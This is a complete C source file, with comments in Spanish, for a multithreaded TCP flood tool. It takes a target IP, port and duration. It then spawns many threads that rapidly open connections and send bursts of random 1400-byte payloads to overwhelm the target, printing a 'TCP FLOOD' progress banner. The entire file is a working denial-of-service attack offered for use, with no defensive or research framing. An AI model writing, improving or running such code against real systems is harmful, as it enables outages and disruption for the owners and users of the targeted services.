#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <linux/tcp.h>
#include <sys/socket.h>
#include <stdint.h>
#include <sys/select.h>
#include <pthread.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>

#define SIZE 1400
#define MAX_ATTEMPTS_PER_LOOP 50
#define CONNECT_TIMEOUT_US 1000  // 1ms para conexión

struct thread_data {
    char ip[16];
    int port;
    time_t end_time;
    unsigned int seed;
    int thread_id;
    volatile int *running;
};

static volatile int running = 1;

static void handle_signal(int sig) {
    running = 0;
}

static int countcpu(void) {
    long cpus = sysconf(_SC_NPROCESSORS_ONLN);
    if (cpus <= 0) return 4;
    return (int)(cpus * 2);  // Doble de hilos que CPUs
}

static int create_raw_socket(void) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock < 0) {
        // Fallback a socket normal si no hay permisos
        sock = socket(AF_INET, SOCK_STREAM, 0);
    }
    return sock;
}

static int setup_socket_options(int sock) {
    int flag = 1;
    
    // Configurar opciones para mejor rendimiento
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &flag, sizeof(flag));
    setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &flag, sizeof(flag));
    
#ifdef TCP_QUICKACK
    setsockopt(sock, IPPROTO_TCP, TCP_QUICKACK, &flag, sizeof(flag));
#endif
    
    // Tamaño de buffer aumentado
    int buf_size = 65536;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
    
    return 0;
}

static int connect_with_timeout(int sock, struct sockaddr_in *dst, int timeout_us) {
    // Configurar socket como no bloqueante
    int flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | O_NONBLOCK);
    
    // Intentar conexión
    int result = connect(sock, (struct sockaddr *)dst, sizeof(*dst));
    
    if (result == 0) {
        // Conexión inmediata exitosa
        fcntl(sock, F_SETFL, flags);  // Restaurar modo bloqueante
        return 0;
    }
    
    if (errno != EINPROGRESS) {
        return -1;
    }
    
    // Esperar con select
    fd_set fdw;
    FD_ZERO(&fdw);
    FD_SET(sock, &fdw);
    
    struct timeval tv;
    tv.tv_sec = 0;
    tv.tv_usec = timeout_us;
    
    if (select(sock + 1, NULL, &fdw, NULL, &tv) <= 0) {
        return -1;
    }
    
    // Verificar estado de la conexión
    int error = 0;
    socklen_t len = sizeof(error);
    if (getsockopt(sock, SOL_SOCKET, SO_ERROR, &error, &len) < 0 || error != 0) {
        return -1;
    }
    
    fcntl(sock, F_SETFL, flags);  // Restaurar modo bloqueante
    return 0;
}

static void *tcp_flood(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(data->port);
    inet_pton(AF_INET, data->ip, &dst.sin_addr);
    
    // Pre-generar payload para este hilo
    char payload[SIZE];
    for (int i = 0; i < SIZE; i++) {
        payload[i] = (char)(rand_r(&data->seed) & 0xFF);
    }
    
    // Crear pool de sockets para reutilizar
    int *socket_pool = calloc(MAX_ATTEMPTS_PER_LOOP, sizeof(int));
    if (!socket_pool) {
        return NULL;
    }
    
    int active_sockets = 0;
    
    while (running && time(NULL) < data->end_time) {
        // Llenar el pool de sockets
        for (int i = active_sockets; i < MAX_ATTEMPTS_PER_LOOP && running; i++) {
            int sock = create_raw_socket();
            if (sock >= 0) {
                setup_socket_options(sock);
                socket_pool[active_sockets++] = sock;
            }
        }
        
        // Intentar conectar y enviar datos
        for (int i = 0; i < active_sockets && running; i++) {
            if (socket_pool[i] <= 0) continue;
            
            // Intentar conexión rápida
            if (connect_with_timeout(socket_pool[i], &dst, CONNECT_TIMEOUT_US) == 0) {
                // Enviar datos en ráfagas
                for (int burst = 0; burst < 10 && running; burst++) {
                    ssize_t sent = send(socket_pool[i], payload, SIZE, MSG_NOSIGNAL | MSG_DONTWAIT);
                    if (sent <= 0) {
                        break;
                    }
                }
            }
            
            // Cerrar y marcar para reutilización
            close(socket_pool[i]);
            socket_pool[i] = 0;
        }
        
        // Limpiar sockets cerrados
        int new_count = 0;
        for (int i = 0; i < active_sockets; i++) {
            if (socket_pool[i] > 0) {
                socket_pool[new_count++] = socket_pool[i];
            }
        }
        active_sockets = new_count;
        
        // Pequeña pausa para evitar sobrecarga de CPU
        usleep(1000);
    }
    
    // Limpiar sockets restantes
    for (int i = 0; i < active_sockets; i++) {
        if (socket_pool[i] > 0) {
            close(socket_pool[i]);
        }
    }
    
    free(socket_pool);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 4) {
        fprintf(stderr, "Uso: %s <ip> <port> <time>\n", argv[0]);
        return 1;
    }
    
    // Configurar manejo de señales
    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);
    
    time_t start_time = time(NULL);
    int duration = atoi(argv[3]);
    time_t end_time = start_time + duration;
    
    int num_threads = countcpu();
    pthread_t *threads = calloc(num_threads, sizeof(pthread_t));
    struct thread_data *thread_args = calloc(num_threads, sizeof(struct thread_data));
    
    if (!threads || !thread_args) {
        perror("calloc");
        free(threads);
        free(thread_args);
        return 1;
    }
    
    printf("[ TCP FLOOD ] Target: %s:%d | Duration: %d s | Threads: %d\n",
           argv[1], atoi(argv[2]), duration, num_threads);
    printf("Starting at: %s", ctime(&start_time));
    fflush(stdout);
    
    // Inicializar datos para cada hilo
    for (int i = 0; i < num_threads; i++) {
        strncpy(thread_args[i].ip, argv[1], sizeof(thread_args[i].ip) - 1);
        thread_args[i].port = atoi(argv[2]);
        thread_args[i].end_time = end_time;
        thread_args[i].seed = (unsigned int)(time(NULL) ^ (uintptr_t)pthread_self() ^ (i << 16));
        thread_args[i].thread_id = i;
        thread_args[i].running = &running;
        
        if (pthread_create(&threads[i], NULL, tcp_flood, &thread_args[i]) != 0) {
            perror("pthread_create");
            running = 0;
            break;
        }
    }
    
    // Mostrar progreso
    while (running && time(NULL) < end_time) {
        sleep(1);
        int remaining = (int)(end_time - time(NULL));
        if (remaining > 0 && remaining % 5 == 0) {
            printf("Time remaining: %d seconds\n", remaining);
            fflush(stdout);
        }
    }
    
    // Esperar a que terminen los hilos
    for (int i = 0; i < num_threads; i++) {
        if (threads[i]) {
            pthread_join(threads[i], NULL);
        }
    }
    
    time_t end = time(NULL);
    printf("\n[ TCP FLOOD ] Finished at: %s", ctime(&end));
    printf("Total duration: %ld seconds\n", (long)(end - start_time));
    
    free(threads);
    free(thread_args);
    return 0;
}
